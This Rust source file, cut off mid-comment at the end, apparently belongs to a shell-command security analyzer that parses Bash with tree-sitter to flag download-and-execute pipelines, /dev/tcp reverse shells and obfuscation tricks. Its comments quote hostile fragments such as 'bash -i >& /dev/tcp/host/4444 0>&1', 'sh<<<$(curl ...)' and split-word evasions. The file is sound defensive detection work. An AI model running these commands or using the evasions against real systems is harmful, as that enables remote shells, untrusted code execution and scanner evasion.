//! `tree-sitter-bash` CST evaluator and lowerer into [`BehaviorGraph`].
//!
//! Handles pipelines, lists (`&&`/`||`/`;`), subshells, `redirected_statement` (including
//! `/dev/tcp/<host>/<port>` FD binding and `>&` / `<&` links), `herestring_redirect`
//! (`sh<<<$(curl ...)`), `process_substitution` (`bash <(curl ...)`), `command_substitution`
//! (`$(...)` / `` `...` ``), `variable_assignment`, `concatenation` (empty-quote/backslash/empty-var
//! token splits), `$IFS` word splitting, ANSI-C `$'...'` quotes, and single-level Bash brace
//! expansion (`{curl,-s,http://...}|{bash,}`).

use tree_sitter::Node;

use crate::ir::{BehaviorGraph, EffectKind, ExecTarget, FetchSource, ValueId};
use crate::lower::{
    EvalEnv, EvalVal, SimpleCmd, decode_printf_hex, is_local_host, lower_simple_command,
};
use crate::parse::{Grammar, MAX_AST_NODES, ParsedSnippet, parse_with_grammar};
use crate::types::{ObfuscationKind, Uncertainty};

pub(crate) fn lower_bash_text(text: &str, env: &mut EvalEnv, graph: &mut BehaviorGraph) {
    // Pre-parse normalization ONLY for constructs where tree-sitter-bash emits ERROR/quirk nodes:
    // 1. Mid-word backslash-newline continuations (`cu\\\nrl` -> `curl`)
    // 2. Leading `\curl` / `\wget` alias-bypass at the start of a subsequent line (`\n\curl` -> `\ncurl`)
    // 3. Single-level Bash brace command expansion (`{curl,-s,http://...}|{bash,}`)
    // 4. `$IFS` / `${IFS}` word separators (`curl$IFS-fsSL${IFS}http://...`)
    let mut pre_obf = Vec::new();
    let expanded = normalize_bash_brace_and_ifs(text, &mut pre_obf);
    for o in &pre_obf {
        graph.record_obfuscation(*o);
    }

    // Guard against upstream `tree-sitter-bash` 0.25.1 C scanner UB (`isdigit(lexer->lookahead)`
    // in `src/scanner.c:1158` reads out of bounds on code points > 0xFF, e.g. `{😀`).
    let safe_expanded = if expanded.chars().any(|c| (c as u32) > 0xFF) {
        expanded
            .chars()
            .map(|c| if (c as u32) > 0xFF { '_' } else { c })
            .collect::<String>()
    } else {
        expanded
    };

    match parse_with_grammar(&safe_expanded, Grammar::Bash) {
        ParsedSnippet::TreeSitter {
            tree, truncated, ..
        } => {
            if truncated {
                graph.record_uncertainty(Uncertainty::InputTruncated);
            }
            let mut visited = 0usize;
            lower_node(
                tree.root_node(),
                safe_expanded.as_bytes(),
                None,
                None,
                false,
                &pre_obf,
                &mut visited,
                env,
                graph,
            );
        }
        ParsedSnippet::TimedOut => {
            graph.record_uncertainty(Uncertainty::ParseTimeout {
                grammar: "bash".into(),
            });
        }
        ParsedSnippet::Cmd { .. } => {}
    }
}

#[allow(clippy::too_many_arguments)]
fn lower_node(
    node: Node<'_>,
    src: &[u8],
    stdin_val: Option<ValueId>,
    stdin_text: Option<String>,
    piped_out: bool,
    inherited_obf: &[ObfuscationKind],
    visited: &mut usize,
    env: &mut EvalEnv,
    graph: &mut BehaviorGraph,
) -> (Option<ValueId>, Option<String>) {
    *visited += 1;
    if *visited > MAX_AST_NODES || !env.tick(graph) || !env.enter_ast(graph) {
        graph.record_uncertainty(Uncertainty::EvalBudgetExceeded);
        return (None, None);
    }
    let res = lower_node_inner(
        node,
        src,
        stdin_val,
        stdin_text,
        piped_out,
        inherited_obf,
        visited,
        env,
        graph,
    );
    env.leave_ast();
    res
}

#[allow(clippy::too_many_arguments)]
fn lower_node_inner(
    node: Node<'_>,
    src: &[u8],
    stdin_val: Option<ValueId>,
    stdin_text: Option<String>,
    piped_out: bool,
    inherited_obf: &[ObfuscationKind],
    visited: &mut usize,
    env: &mut EvalEnv,
    graph: &mut BehaviorGraph,
) -> (Option<ValueId>, Option<String>) {

    match node.kind() {
        "for_statement" => {
            // Bind `for f in <items>; do ...; done` so `cat $f` resolves to the loop target!
            if let Some(var_node) = node.child_by_field_name("variable") {
                let var_name = node_text(var_node, src);
                let mut cursor = node.walk();
                for child in node.named_children(&mut cursor) {
                    if child.kind() != "variable_name" && child.kind() != "do_group" {
                        let ev = eval_word(child, src, inherited_obf, visited, env, graph);
                        if ev.text.is_some() || ev.value_id.is_some() {
                            env.set_var(&var_name, ev, graph);
                            break;
                        }
                    }
                }
            }
            let mut cursor = node.walk();
            let mut last = (None, None);
            for child in node.named_children(&mut cursor) {
                if child.kind() == "do_group" {
                    last = lower_node(
                        child,
                        src,
                        None,
                        None,
                        false,
                        inherited_obf,
                        visited,
                        env,
                        graph,
                    );
                }
            }
            last
        }

        "program" | "compound_statement" | "subshell" | "do_group" | "if_statement"
        | "while_statement" | "function_definition" | "ERROR" => {
            let is_subshell = node.kind() == "subshell";
            let child_piped = piped_out && node.kind() != "program";
            // MR-32: Propagate piped stdin into groups/subshells/loops (`curl ... | (cd /tmp; sh)`,
            // `curl ... | { sh; }`, `curl ... | while read l; do eval "$l"; done`).
            // MR-30: Isolate `cd` inside subshells `(cd /opt)` so it doesn't leak outside.
            let prev_stdin = if node.kind() != "program" && stdin_val.is_some() {
                let prev = env.inherited_stdin.clone();
                env.inherited_stdin = stdin_val.map(|v| (v, stdin_text.clone()));
                Some(prev)
            } else {
                None
            };
            let prev_cwd = if is_subshell {
                Some((env.cwd.clone(), env.saw_cd))
            } else {
                None
            };
            let mut cursor = node.walk();
            let mut last = (None, None);
            for child in node.named_children(&mut cursor) {
                last = lower_node(
                    child,
                    src,
                    None,
                    None,
                    child_piped,
                    inherited_obf,
                    visited,
                    env,
                    graph,
                );
            }
            if let Some(prev) = prev_stdin {
                env.inherited_stdin = prev;
            }
            if let Some((cwd, saw_cd)) = prev_cwd {
                env.cwd = cwd;
                env.saw_cd = saw_cd;
            }
            last
        }

        "list" => {
            let prev_stdin = if stdin_val.is_some() {
                let prev = env.inherited_stdin.clone();
                env.inherited_stdin = stdin_val.map(|v| (v, stdin_text.clone()));
                Some(prev)
            } else {
                None
            };
            let mut cursor = node.walk();
            let children: Vec<Node<'_>> = node.named_children(&mut cursor).collect();
            let mut last = (None, None);
            for (idx, child) in children.iter().enumerate() {
                let is_last = idx + 1 == children.len();
                last = lower_node(
                    *child,
                    src,
                    None,
                    None,
                    piped_out && is_last,
                    inherited_obf,
                    visited,
                    env,
                    graph,
                );
            }
            if let Some(prev) = prev_stdin {
                env.inherited_stdin = prev;
            }
            last
        }

        "pipeline" => {
            let mut cursor = node.walk();
            let stages: Vec<Node<'_>> = node.named_children(&mut cursor).collect();
            let unfolded_before = graph.unfolded_snippets.len();
            let mut cur_val = stdin_val;
            let mut cur_text = stdin_text;
            let mut saw_fetch_in_pipe = false;
            for (idx, stage) in stages.iter().enumerate() {
                let effects_before = graph.effects.len();
                let has_next = idx + 1 < stages.len() || piped_out;
                let (nv, nt) = lower_node(
                    *stage,
                    src,
                    cur_val,
                    cur_text,
                    has_next,
                    inherited_obf,
                    visited,
                    env,
                    graph,
                );
                let stage_added_fetch = graph.effects[effects_before..]
                    .iter()
                    .any(|e| matches!(e.kind, EffectKind::Fetch { .. }));
                let stage_added_run = graph.effects[effects_before..]
                    .iter()
                    .any(|e| matches!(e.kind, EffectKind::Run { .. }));
                if saw_fetch_in_pipe && !stage_added_run && nv.is_none() {
                    let stage_raw = node_text(*stage, src).to_ascii_lowercase();
                    if stage_looks_like_unlinked_exec_sink(&stage_raw) {
                        graph.saw_dl_exec_pipeline = true;
                    }
                }
                if stage_added_fetch {
                    saw_fetch_in_pipe = true;
                }
                cur_val = nv;
                cur_text = nt;
            }
            if stages.len() > 1 && graph.unfolded_snippets.len() >= unfolded_before + 2 {
                let joined_pipe = graph.unfolded_snippets[unfolded_before..].join(" | ");
                if !graph.unfolded_snippets.contains(&joined_pipe) {
                    graph.unfolded_snippets.push(joined_pipe);
                }
            }
            (cur_val, cur_text)
        }

        "variable_assignment" => {
            if let Some(name_node) = node.child_by_field_name("name") {
                let name = node_text(name_node, src);
                let val = if let Some(val_node) = node.child_by_field_name("value") {
                    eval_word(val_node, src, inherited_obf, visited, env, graph)
                } else {
                    EvalVal::literal("")
                };
                env.set_var(&name, val, graph);
            }
            (None, None)
        }

        "redirected_statement" => {
            lower_redirected_statement(
                node,
                src,
                stdin_val,
                stdin_text,
                piped_out,
                inherited_obf,
                visited,
                env,
                graph,
            )
        }

        "command" => lower_command_node(
            node,
            src,
            stdin_val,
            stdin_text,
            None,
            None,
            piped_out,
            inherited_obf,
            visited,
            env,
            graph,
        ),

        _ => {
            let mut cursor = node.walk();
            let mut last = (None, None);
            for child in node.named_children(&mut cursor) {
                last = lower_node(
                    child,
                    src,
                    stdin_val,
                    stdin_text.clone(),
                    piped_out,
                    inherited_obf,
                    visited,
                    env,
                    graph,
                );
            }
            last
        }
    }
}

#[allow(clippy::too_many_arguments)]
fn lower_redirected_statement(
    node: Node<'_>,
    src: &[u8],
    mut stdin_val: Option<ValueId>,
    mut stdin_text: Option<String>,
    piped_out: bool,
    inherited_obf: &[ObfuscationKind],
    visited: &mut usize,
    env: &mut EvalEnv,
    graph: &mut BehaviorGraph,
) -> (Option<ValueId>, Option<String>) {
    let mut redirect_out: Option<String> = None;
    let mut redirect_in: Option<String> = None;
    let mut body_node: Option<Node<'_>> = None;
    let mut dev_tcp_fd: Option<(Option<u8>, String, String)> = None;
    let mut has_0_to_1 = false;
    let mut heredoc_texts: Vec<String> = Vec::new();
    let full_raw = node_text(node, src);
    if full_raw.contains("0>&1") {
        has_0_to_1 = true;
    }

    let mut cursor = node.walk();
    for child in node.named_children(&mut cursor) {
        match child.kind() {
            "file_redirect" => {
                let raw_redir = node_text(child, src);
                let dest_ev = child
                    .child_by_field_name("destination")
                    .map(|d| eval_word(d, src, inherited_obf, visited, env, graph))
                    .unwrap_or_default();
                let dest = dest_ev.text.unwrap_or_default();
                let fd = child
                    .child_by_field_name("descriptor")
                    .and_then(|d| node_text(d, src).parse::<u8>().ok());

                if let Some((host, port)) = parse_dev_tcp_path(&dest)
                    .or_else(|| find_dev_tcp_in_raw(&raw_redir))
                {
                    dev_tcp_fd = Some((fd, host, port));
                } else if raw_redir.contains("0>&1") || (fd == Some(0) && raw_redir.contains(">&1")) {
                    has_0_to_1 = true;
                } else if raw_redir.contains("<&") {
                    redirect_in = Some(format!("<&{dest}"));
                } else if raw_redir.trim_start().starts_with('<') {
                    if dest_ev.value_id.is_some() {
                        // `< <(curl -s http://...)` — process substitution redirected into stdin!
                        stdin_val = dest_ev.value_id;
                    } else if !dest.is_empty() {
                        redirect_in = Some(dest);
                    }
                } else if raw_redir.contains('>') && !raw_redir.contains(">&") {
                    redirect_out = Some(dest);
                }
            }
            "heredoc_redirect" => {
                let mut hc = child.walk();
                for sub in child.named_children(&mut hc) {
                    if sub.kind() == "heredoc_body" {
                        heredoc_texts.push(node_text(sub, src));
                    }
                }
            }
            "herestring_redirect" => {
                // `sh<<<$(curl ...)` or `bash <<< "curl -s ... | sh"`
                let mut hc = child.walk();
                for sub in child.named_children(&mut hc) {
                    let ev = eval_word(sub, src, inherited_obf, visited, env, graph);
                    if ev.value_id.is_some() {
                        stdin_val = ev.value_id;
                    }
                    if ev.text.is_some() {
                        stdin_text = ev.text;
                    }
                }
            }
            _ => {
                if body_node.is_none() {
                    body_node = Some(child);
                }
            }
        }
    }
    if dev_tcp_fd.is_none()
        && let Some((host, port)) = find_dev_tcp_in_raw(&full_raw)
    {
        dev_tcp_fd = Some((None, host, port));
    }

    // Handle `bash <<EOF\n...\nEOF`: lower heredoc body recursively when fed into a shell
    if !heredoc_texts.is_empty()
        && let Some(body) = body_node
    {
        let b_low = node_text(body, src).to_ascii_lowercase();
        let head = b_low.split_whitespace().next().unwrap_or("");
        if matches!(head, "sh" | "bash" | "zsh" | "dash" | "ksh" | "powershell" | "pwsh") {
            let g = if matches!(head, "powershell" | "pwsh") {
                Grammar::PowerShell
            } else {
                Grammar::Bash
            };
            for hbody in heredoc_texts {
                crate::lower::lower_text_with_grammar(&hbody, g, env, graph);
            }
            return (None, None);
        }
    }

    // Handle `/dev/tcp/<host>/<port>` / `/dev/udp/<host>/<port>` redirection
    if let Some((fd_opt, host, port)) = dev_tcp_fd {
        let vid = graph.alloc_value();
        graph.add_effect(
            EffectKind::Fetch {
                source: FetchSource::RawSocket { host, port },
                output: vid,
                tool: "/dev/tcp".into(),
            },
            inherited_obf.to_vec(),
        );
        if let Some(fd) = fd_opt {
            env.fd_values.insert(fd, vid);
        }
        // `bash -i >& /dev/tcp/host/4444 0>&1` is an interactive reverse shell!
        if has_0_to_1 {
            graph.add_effect(
                EffectKind::Run {
                    target: ExecTarget::Value(vid),
                    interpreter: "bash".into(),
                },
                inherited_obf.to_vec(),
            );
            return (Some(vid), None);
        }
        // Check if body itself is `exec` (just opens FD) vs `bash -i`
        if let Some(body) = body_node {
            let btext = node_text(body, src).to_ascii_lowercase();
            if btext.trim() == "exec" {
                return (Some(vid), None);
            }
        }
    }

    if let Some(body) = body_node {
        if body.kind() == "command" {
            return lower_command_node(
                body,
                src,
                stdin_val,
                stdin_text,
                redirect_out,
                redirect_in,
                piped_out,
                inherited_obf,
                visited,
                env,
                graph,
            );
        }
        // `curl ... -o x.sh && bash<x.sh`: tree-sitter-bash wraps the entire `list` inside
        // `redirected_statement`, so attach the redirection to the LAST command of the list!
        if body.kind() == "list" {
            let mut lc = body.walk();
            let items: Vec<Node<'_>> = body.named_children(&mut lc).collect();
            let mut last = (None, None);
            for (idx, item) in items.iter().enumerate() {
                if idx + 1 == items.len() && item.kind() == "command" {
                    last = lower_command_node(
                        *item,
                        src,
                        stdin_val,
                        stdin_text.clone(),
                        redirect_out.clone(),
                        redirect_in.clone(),
                        piped_out,
                        inherited_obf,
                        visited,
                        env,
                        graph,
                    );
                } else {
                    last = lower_node(
                        *item,
                        src,
                        None,
                        None,
                        false,
                        inherited_obf,
                        visited,
                        env,
                        graph,
                    );
                }
            }
            return last;
        }
        let (out_val, out_text) = lower_node(
            body,
            src,
            stdin_val,
            stdin_text,
            piped_out || redirect_out.is_some(),
            inherited_obf,
            visited,
            env,
            graph,
        );
        if let (Some(vid), Some(redir)) = (out_val, redirect_out.as_deref())
            && let Some(path) = env.parse_path(redir)
        {
            if !graph.has_write_for(vid, &path) {
                graph.add_effect(
                    EffectKind::Write {
                        input: vid,
                        path: path.clone(),
                    },
                    inherited_obf.to_vec(),
                );
            }
            if let Some(ref txt) = out_text
                && !txt.trim().is_empty()
                && env.written_texts.len() < crate::lower::MAX_ENV_VARS
            {
                env.written_texts
                    .insert(path.full.clone(), (txt.clone(), inherited_obf.to_vec()));
            }
        }
        return (out_val, out_text);
    }

    (None, None)
}

#[allow(clippy::too_many_arguments)]
fn lower_command_node(
    node: Node<'_>,
    src: &[u8],
    mut stdin_val: Option<ValueId>,
    mut stdin_text: Option<String>,
    mut redirect_out: Option<String>,
    mut redirect_in: Option<String>,
    piped_out: bool,
    inherited_obf: &[ObfuscationKind],
    visited: &mut usize,
    env: &mut EvalEnv,
    graph: &mut BehaviorGraph,
) -> (Option<ValueId>, Option<String>) {
    let mut name_val: Option<EvalVal> = None;
    let mut args: Vec<EvalVal> = Vec::new();
    let mut obf: Vec<ObfuscationKind> = inherited_obf.to_vec();

    let mut cursor = node.walk();
    for child in node.named_children(&mut cursor) {
        match child.kind() {
            "variable_assignment" => {
                if let Some(n) = child.child_by_field_name("name") {
                    let var_name = node_text(n, src);
                    let v = child
                        .child_by_field_name("value")
                        .map(|vn| eval_word(vn, src, inherited_obf, visited, env, graph))
                        .unwrap_or_else(|| EvalVal::literal(""));
                    let vl = var_name.to_ascii_lowercase();
                    // Proxy / MITM env overrides on a command (`https_proxy=evil.example:8 curl ...`)
                    // must prevent allowlisting that command's download!
                    if matches!(
                        vl.as_str(),
                        "http_proxy" | "https_proxy" | "all_proxy" | "curl_home" | "ssl_cert_file"
                    ) {
                        args.push(EvalVal::literal(format!("--url={}", v.text.as_deref().unwrap_or("proxy"))));
                    }
                    env.set_var(&var_name, v, graph);
                }
            }
            "command_name" => {
                let mut nc = child.walk();
                if let Some(inner) = child.named_children(&mut nc).next() {
                    let ev = eval_word(inner, src, inherited_obf, visited, env, graph);
                    for o in &ev.obfuscations {
                        if !obf.contains(o) {
                            obf.push(*o);
                        }
                    }
                    name_val = Some(ev);
                } else {
                    name_val = Some(EvalVal::literal(node_text(child, src)));
                }
            }
            "file_redirect" => {
                let raw_redir = node_text(child, src);
                let dest_ev = child
                    .child_by_field_name("destination")
                    .map(|d| eval_word(d, src, inherited_obf, visited, env, graph))
                    .unwrap_or_default();
                let dest = dest_ev.text.unwrap_or_default();
                if let Some((host, port)) = parse_dev_tcp_path(&dest)
                    .or_else(|| find_dev_tcp_in_raw(&raw_redir))
                {
                    let vid = graph.alloc_value();
                    graph.add_effect(
                        EffectKind::Fetch {
                            source: FetchSource::RawSocket { host, port },
                            output: vid,
                            tool: "/dev/tcp".into(),
                        },
                        obf.clone(),
                    );
                    if raw_redir.contains("0>&1") {
                        graph.add_effect(
                            EffectKind::Run {
                                target: ExecTarget::Value(vid),
                                interpreter: "bash".into(),
                            },
                            obf.clone(),
                        );
                    }
                    stdin_val = Some(vid);
                } else if raw_redir.contains("<&") {
                    redirect_in = Some(format!("<&{dest}"));
                } else if raw_redir.trim_start().starts_with('<') {
                    if dest_ev.value_id.is_some() {
                        stdin_val = dest_ev.value_id;
                    } else if !dest.is_empty() {
                        redirect_in = Some(dest);
                    }
                } else if raw_redir.contains('>') && !raw_redir.contains(">&") {
                    redirect_out = Some(dest);
                }
            }
            "herestring_redirect" => {
                let mut hc = child.walk();
                for sub in child.named_children(&mut hc) {
                    let ev = eval_word(sub, src, inherited_obf, visited, env, graph);
                    if ev.value_id.is_some() {
                        stdin_val = ev.value_id;
                    }
                    if ev.text.is_some() {
                        stdin_text = ev.text;
                    }
                }
            }
            _ => {
                let ev = eval_word(child, src, inherited_obf, visited, env, graph);
                args.push(ev);
            }
        }
    }

    let Some(name_ev) = name_val else {
        return (None, None);
    };
    let name = name_ev.text.unwrap_or_default();
    if name.is_empty() {
        return (None, None);
    }

    // Handle `bash -i >& /dev/tcp/... 0>&1` where `0>&1` parsed as a separate redirect/arg
    if matches!(name.as_str(), "bash" | "sh") && stdin_val.is_some() && redirect_in.is_none() {
        // Check if any redirect on this command was `/dev/tcp` and another was `0>&1`
        let raw_cmd = node_text(node, src);
        if raw_cmd.contains("/dev/tcp/") || raw_cmd.contains("/dev/udp/") {
            if raw_cmd.contains("0>&1") {
                graph.add_effect(
                    EffectKind::Run {
                        target: ExecTarget::Value(stdin_val.unwrap()),
                        interpreter: name,
                    },
                    obf,
                );
                return (stdin_val, None);
            }
        }
    }

    // Handle `bash <&3` / `sh <&3` reading directly from a socket FD
    if matches!(name.as_str(), "bash" | "sh" | "zsh" | "dash")
        && let Some(ref rin) = redirect_in
        && let Some(digits) = rin.strip_prefix("<&")
        && let Ok(fd) = digits.parse::<u8>()
        && let Some(&fd_val) = env.fd_values.get(&fd)
    {
        stdin_val = Some(fd_val);
    }

    let simple = SimpleCmd {
        name,
        args,
        stdin_val,
        stdin_text,
        redirect_out,
        redirect_in,
        obfuscations: obf,
        ps_call_operator: false,
        piped_out,
    };
    lower_simple_command(simple, env, graph)
}

/// Evaluate a Bash CST word/expression node into an [`EvalVal`], handling quote/backslash splits,
/// empty variable splits (`$@`, `$*`, `$9`, `${x}`), empty command substitutions (`$()`, `` `` ``),
/// ANSI-C `$'...'` quotes, variable lookups, and nested `$(...)` / `<(...)` subcommands.
fn eval_word(
    node: Node<'_>,
    src: &[u8],
    inherited_obf: &[ObfuscationKind],
    visited: &mut usize,
    env: &mut EvalEnv,
    graph: &mut BehaviorGraph,
) -> EvalVal {
    *visited += 1;
    if *visited > MAX_AST_NODES || !env.enter_ast(graph) {
        graph.record_uncertainty(Uncertainty::EvalBudgetExceeded);
        return EvalVal::dynamic(None);
    }
    let res = eval_word_inner(node, src, inherited_obf, visited, env, graph);
    env.leave_ast();
    res
}

fn eval_word_inner(
    node: Node<'_>,
    src: &[u8],
    inherited_obf: &[ObfuscationKind],
    visited: &mut usize,
    env: &mut EvalEnv,
    graph: &mut BehaviorGraph,
) -> EvalVal {

    match node.kind() {
        "word" | "number" => {
            let raw = node_text(node, src);
            let (unescaped, had_obf_bs) = unescape_bash_word(&raw);
            let mut ev = EvalVal::literal(unescaped);
            if had_obf_bs {
                ev.push_obf(ObfuscationKind::QuoteOrBackslashSplit);
            }
            ev
        }
        "raw_string" => {
            let raw = node_text(node, src);
            let inner = raw
                .strip_prefix('\'')
                .and_then(|s| s.strip_suffix('\''))
                .unwrap_or(&raw);
            EvalVal::literal(inner)
        }
        "ansi_c_string" => {
            let raw = node_text(node, src);
            let inner = raw
                .strip_prefix("$'")
                .and_then(|s| s.strip_suffix('\''))
                .unwrap_or(&raw);
            let decoded = decode_printf_hex(inner);
            let mut ev = EvalVal::literal(decoded);
            ev.push_obf(ObfuscationKind::AnsiCQuote);
            ev
        }
        "string" => {
            let mut out = String::new();
            let mut obf = Vec::new();
            let mut val_id = None;
            let mut cursor = node.walk();
            for child in node.named_children(&mut cursor) {
                match child.kind() {
                    "string_content" => out.push_str(&node_text(child, src)),
                    "simple_expansion" | "expansion" | "command_substitution" => {
                        let sub = eval_word(child, src, inherited_obf, visited, env, graph);
                        if let Some(t) = sub.text {
                            out.push_str(&t);
                        }
                        if sub.value_id.is_some() {
                            val_id = sub.value_id;
                        }
                        for o in sub.obfuscations {
                            if !obf.contains(&o) {
                                obf.push(o);
                            }
                        }
                    }
                    _ => out.push_str(&node_text(child, src)),
                }
            }
            EvalVal {
                text: Some(out),
                value_id: val_id,
                obfuscations: obf,
            }
        }
        "concatenation" => {
            let raw_concat = node_text(node, src);
            let mut out = String::new();
            let mut obf = Vec::new();
            let mut val_id = None;
            let mut had_empty_piece = raw_concat.contains("``") || raw_concat.contains("$()");
            let mut had_alpha_piece = false;

            let mut cursor = node.walk();
            let children: Vec<Node<'_>> = node.named_children(&mut cursor).collect();
            for (ci, child) in children.iter().enumerate() {
                let piece = eval_word(*child, src, inherited_obf, visited, env, graph);
                let piece_text = piece.text.as_deref().unwrap_or("");
                if piece_text.is_empty()
                    && matches!(
                        child.kind(),
                        "raw_string"
                            | "string"
                            | "simple_expansion"
                            | "expansion"
                            | "command_substitution"
                    )
                {
                    let is_path_env_prefix = matches!(child.kind(), "simple_expansion" | "expansion")
                        && ci + 1 < children.len()
                        && node_text(children[ci + 1], src).starts_with(['/', '\\']);
                    if !is_path_env_prefix {
                        had_empty_piece = true;
                    }
                } else if piece_text.bytes().any(|b| b.is_ascii_alphabetic()) {
                    had_alpha_piece = true;
                }
                out.push_str(piece_text);
                if piece.value_id.is_some() {
                    val_id = piece.value_id;
                }
                for o in piece.obfuscations {
                    if !obf.contains(&o) {
                        obf.push(o);
                    }
                }
            }
            if had_empty_piece && had_alpha_piece {
                if !obf.contains(&ObfuscationKind::QuoteOrBackslashSplit) {
                    obf.push(ObfuscationKind::QuoteOrBackslashSplit);
                }
            }
            EvalVal {
                text: Some(out),
                value_id: val_id,
                obfuscations: obf,
            }
        }
        "simple_expansion" | "expansion" => {
            let raw = node_text(node, src);
            let inner = raw
                .trim_start_matches('$')
                .trim_matches(|c| c == '{' || c == '}');
            // Bash parameter substitution `${u//Z/}` / `${u/old/new}` and substring slice `${u:1}` / `${u:1:5}`
            if let Some(ev) = eval_bash_param_expansion(inner, env) {
                return ev;
            }
            let var_name = inner;
            // Empty positional / special WAF splits: `$@`, `$*`, `$9`, or `$9url` (in POSIX `$9`
            // expands to empty and the trailing `url` is literal text!)
            if matches!(var_name, "@" | "*") {
                let mut ev = EvalVal::literal("");
                ev.push_obf(ObfuscationKind::QuoteOrBackslashSplit);
                return ev;
            }
            if var_name.as_bytes().first().is_some_and(u8::is_ascii_digit) {
                let tail = &var_name[1..];
                let mut ev = EvalVal::literal(tail);
                ev.push_obf(ObfuscationKind::QuoteOrBackslashSplit);
                return ev;
            }
            if let Some(bound) = env.get_var(var_name).cloned() {
                if bound.text.is_some() || bound.value_id.is_some() {
                    let mut ev = bound;
                    ev.push_obf(ObfuscationKind::VariableFold);
                    return ev;
                }
                // Variable was bound to a dynamic / unresolvable command substitution (e.g.
                // `u=$(echo ... | tr ...)`): keep raw `$u` so downstream `curl -s $u` sees
                // a dynamic operand instead of an empty string!
                return EvalVal::literal(raw);
            }
            // Unset single/short `${x}` inside a concatenation acts as an empty split
            // (except path prefixes like `$HOME/x`, `$TMPDIR/a.sh`, `$DIR/run.sh`).
            let is_path_env = matches!(
                var_name.to_ascii_uppercase().as_str(),
                "HOME" | "TMPDIR" | "TEMP" | "TMP" | "PWD" | "USER" | "PATH" | "SHELL"
            ) || node
                .next_named_sibling()
                .is_some_and(|s| node_text(s, src).starts_with(['/', '\\']));
            if node.parent().is_some_and(|p| p.kind() == "concatenation")
                && !is_path_env
                && var_name.len() <= 8
                && var_name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
            {
                let mut ev = EvalVal::literal("");
                ev.push_obf(ObfuscationKind::QuoteOrBackslashSplit);
                return ev;
            }
            EvalVal::literal(raw)
        }
        "command_substitution" | "process_substitution" => {
            let raw = node_text(node, src);
            let inner_trimmed = raw
                .trim_start_matches("$(")
                .trim_start_matches("<(")
                .trim_start_matches('`')
                .trim_end_matches(')')
                .trim_end_matches('`')
                .trim();
            if inner_trimmed.is_empty() {
                let mut ev = EvalVal::literal("");
                ev.push_obf(ObfuscationKind::QuoteOrBackslashSplit);
                return ev;
            }
            let mut cursor = node.walk();
            let mut last = (None, None);
            for child in node.named_children(&mut cursor) {
                last = lower_node(
                    child,
                    src,
                    None,
                    None,
                    false,
                    inherited_obf,
                    visited,
                    env,
                    graph,
                );
            }
            EvalVal {
                text: last.1,
                value_id: last.0,
                obfuscations: Vec::new(),
            }
        }
        _ => EvalVal::literal(node_text(node, src)),
    }
}

fn node_text(node: Node<'_>, src: &[u8]) -> String {
    node.utf8_text(src).unwrap_or("").to_string()
}

/// Unescape intra-word backslashes (`c\url` -> `curl`, mid-word `cu\\\nrl` -> `curl`) while
/// leaving ordinary Windows paths untouched.
fn unescape_bash_word(raw: &str) -> (String, bool) {
    if !raw.contains('\\') {
        return (raw.to_string(), false);
    }
    let bytes = raw.as_bytes();
    let n = bytes.len();
    let mut out = String::with_capacity(n);
    let mut i = 0;
    let mut obfuscated = false;

    while i < n {
        if bytes[i] == b'\\' && i + 1 < n {
            // Backslash-newline continuation `cu\\\nrl`
            if bytes[i + 1] == b'\n' {
                obfuscated = true;
                i += 2;
                continue;
            }
            if bytes[i + 1] == b'\r' && i + 2 < n && bytes[i + 2] == b'\n' {
                obfuscated = true;
                i += 3;
                continue;
            }
            // Mid-word backslash before ASCII letter (`c\url`, `b\ash`):
            // - Leading `\curl` (`i == 0` or right after whitespace/newline) is standard POSIX
            //   alias-bypass (e.g. RVM official installer), NOT obfuscation.
            // - Backslash after `:`, `.`, or `\` (`C:\foo`, `.\a.exe`) is a Windows path separator.
            if bytes[i + 1].is_ascii_alphabetic() {
                let preceded_by_win_path = i > 0 && matches!(bytes[i - 1], b':' | b'.' | b'\\');
                if !preceded_by_win_path {
                    if i > 0 && !bytes[i - 1].is_ascii_whitespace() {
                        obfuscated = true;
                    }
                    out.push(bytes[i + 1] as char);
                    i += 2;
                    continue;
                }
            }
        }
        let ch = raw[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    (out, obfuscated)
}

/// Minimal pre-parse normalization for `$IFS`/`${IFS}` word separators and single-level Bash
/// brace command expansion (`{curl,-fsSL,https://...}|{bash,}`), since `tree-sitter-bash` does
/// not split words on `$IFS` or parse `{cmd,arg}` at command position.
fn normalize_bash_brace_and_ifs(input: &str, obf: &mut Vec<ObfuscationKind>) -> String {
    if !input.contains("$IFS")
        && !input.contains("${IFS}")
        && !input.contains('{')
        && !input.contains('\\')
        && !input.contains("$@")
        && !input.contains("$*")
    {
        return input.to_string();
    }
    let mut text = input.to_string();

    // 0. Mid-word POSIX special-var command splits (`c$@u$*r$9l` -> `curl`) when wedged
    // directly between ASCII letters (since tree-sitter-bash splits `$*` out of concatenations).
    if text.contains("$@") || text.contains("$*") {
        let mut out = String::with_capacity(text.len());
        let bytes = text.as_bytes();
        let n = bytes.len();
        let mut i = 0;
        let mut stripped = false;
        while i < n {
            if bytes[i] == b'$'
                && i > 0
                && i + 2 < n
                && bytes[i - 1].is_ascii_alphabetic()
                && matches!(bytes[i + 1], b'@' | b'*' | b'1'..=b'9')
                && bytes[i + 2].is_ascii_alphabetic()
            {
                stripped = true;
                i += 2;
                continue;
            }
            let ch = text[i..].chars().next().unwrap();
            out.push(ch);
            i += ch.len_utf8();
        }
        if stripped {
            obf.push(ObfuscationKind::QuoteOrBackslashSplit);
            text = out;
        }
    }

    // 0a. Mid-word backslash-newline continuations (`cu\\\nrl` -> `curl`, `s\\\nh` -> `sh`)
    if text.contains("\\\n") || text.contains("\\\r\n") {
        let mut out = String::with_capacity(text.len());
        let bytes = text.as_bytes();
        let n = bytes.len();
        let mut i = 0;
        let mut joined = false;
        while i < n {
            if bytes[i] == b'\\' {
                let skip = if i + 1 < n && bytes[i + 1] == b'\n' {
                    Some(2)
                } else if i + 2 < n && bytes[i + 1] == b'\r' && bytes[i + 2] == b'\n' {
                    Some(3)
                } else {
                    None
                };
                if let Some(sk) = skip
                    && i > 0
                    && i + sk < n
                    && bytes[i - 1].is_ascii_alphabetic()
                    && bytes[i + sk].is_ascii_alphabetic()
                {
                    joined = true;
                    i += sk;
                    continue;
                }
            }
            let ch = text[i..].chars().next().unwrap();
            out.push(ch);
            i += ch.len_utf8();
        }
        if joined {
            obf.push(ObfuscationKind::QuoteOrBackslashSplit);
            text = out;
        }
    }

    // 0b. Line-start alias bypass (`\n\curl`, `\n\wget`) — `tree-sitter-bash` mis-parses `\n\`
